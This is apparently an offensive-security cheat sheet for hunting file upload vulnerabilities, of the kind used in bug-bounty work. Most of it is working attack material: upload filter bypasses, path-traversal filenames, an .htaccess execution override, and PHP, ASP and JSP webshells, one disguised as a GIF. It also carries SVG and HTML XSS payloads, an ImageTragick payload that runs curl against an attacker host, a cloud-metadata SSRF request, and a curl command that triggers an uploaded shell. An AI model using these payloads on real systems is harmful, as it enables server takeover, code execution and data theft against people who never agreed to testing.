# Hunt: File Upload Vulnerabilities

## Attack Goals

1. Upload a webshell → RCE
2. Upload malicious content → XSS (SVG, HTML)
3. Upload oversized files → DoS
4. Path traversal in filename → overwrite files
5. XXE via DOCX/SVG upload
6. SSRF via file processing

## Bypass Techniques

### Extension Bypass

```bash
# PHP variants
shell.php
shell.php5
shell.php4
shell.php3
shell.php2
shell.phtml
shell.pHp (case change)
shell.php.jpg (double extension — if server checks first extension)
shell.jpg.php (double extension — if server checks last extension)
shell.php%00.jpg (null byte — older PHP)
shell.php;.jpg

# ASP/ASPX
shell.aspx
shell.asp
shell.cer
shell.asa

# JSP
shell.jsp
shell.jspx
shell.jspf

# Node.js
shell.js

# Python WSGI
shell.wsgi
shell.py

# Perl
shell.pl
shell.cgi
```

### MIME Type Bypass

```
# Change Content-Type while keeping dangerous extension
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg      ← fake MIME type

# Magic bytes: add image header bytes at start of PHP
\xFF\xD8\xFF<?php system($_GET['cmd']); ?>
```

### .htaccess Upload

```apache
# If Apache allows .htaccess override and you can upload it:
AddType application/x-httpd-php .jpg
# Now any .jpg uploaded will be executed as PHP
```

### Content-Type: Everything Allowed

```bash
curl -X POST https://target.com/upload \
  -H "Authorization: Bearer TOKEN" \
  -F "file=@shell.php;type=image/jpeg"
```

### Path Traversal in Filename

```
filename="../../../../var/www/html/shell.php"
filename="../../webroot/shell.php"
filename="../../../server/webapps/ROOT/shell.php"
filename="....//....//....//etc/cron.d/shell"
```

**URL-encoded:**
```
filename="..%2F..%2F..%2Fvar%2Fwww%2Fhtml%2Fshell.php"
filename="..%252F..%252Fwebroot%252Fshell.php"
```

## Webshells

### PHP Webshell (Minimal)
```php
<?php system($_GET['cmd']); ?>
```

### PHP Webshell (Stealth — hidden in image)
```php
GIF89a<?php system($_GET['c']); ?>
```
Save as `image.php.gif` or just inject into a valid GIF file.

### PHP Webshell (Full-featured)
```php
<?php if(isset($_REQUEST['cmd'])){ $cmd = ($_REQUEST['cmd']); system($cmd); } ?>
```

### ASP Webshell
```asp
<%
  Dim oShell
  Set oShell = Server.CreateObject("WSCRIPT.SHELL")
  Call oShell.Run("cmd.exe /c " & Request.Form("cmd"), 0, True)
%>
```

### JSP Webshell
```jsp
<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>
```

## XSS via File Upload

### SVG XSS
```xml
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg version="1.1" xmlns="http://www.w3.org/2000/svg">
  <script type="text/javascript">alert(document.domain);</script>
</svg>
```

### HTML Upload XSS
```html
<html><body><script>alert(document.domain)</script></body></html>
```
Upload as `.html` if allowed. If served with correct MIME type, executes.

## ImageTragick (CVE-2016-3714)

```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://ATTACKER.com/|curl http://ATTACKER.com/`id`)'
pop graphic-context
```
Save as `exploit.mvg` and upload as image. Triggers if ImageMagick < 6.9.3-9 processes it.

## SSRF via File Processing

```
# If upload triggers server-side processing (resize, preview):
# Submit URL instead of file (if endpoint accepts URLs)
POST /upload
{"url": "http://169.254.169.254/latest/meta-data/"}

# Or submit file with SSRF payload embedded
# (see ssrf.md and xxe.md for SVG/DOCX vectors)
```

## Finding Upload Functionality

```bash
# Common upload endpoints
/upload
/upload/file
/api/upload
/api/attachments
/api/images
/admin/upload
/profile/avatar
/settings/logo
/files/upload
/documents/upload

# JavaScript source for upload endpoints
grep -r "upload\|multipart\|FormData" js/

# Headers that reveal upload processing
X-Amz-Bucket → S3 upload
X-Upload-Content → chunked upload
```

## Post-Upload Access

```bash
# Find where file is served
# Check response for URL
# Common paths:
/uploads/FILENAME
/files/FILENAME
/static/uploads/FILENAME
/media/FILENAME
/assets/FILENAME
/user_content/FILENAME

# If S3: https://BUCKET.s3.amazonaws.com/FILENAME
# If GCS: https://storage.googleapis.com/BUCKET/FILENAME

# Access and trigger webshell
curl "https://target.com/uploads/shell.php?cmd=id"
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Webshell upload → RCE | Critical |
| Path traversal overwriting files | High-Critical |
| SVG/HTML XSS via upload (direct access) | Medium-High |
| SVG/HTML XSS via upload (admin views) | High |
| ImageTragick SSRF/RCE | Critical |
| Unrestricted DOCX upload → XXE | High |
| Upload DoS (no size limit) | Low-Medium |
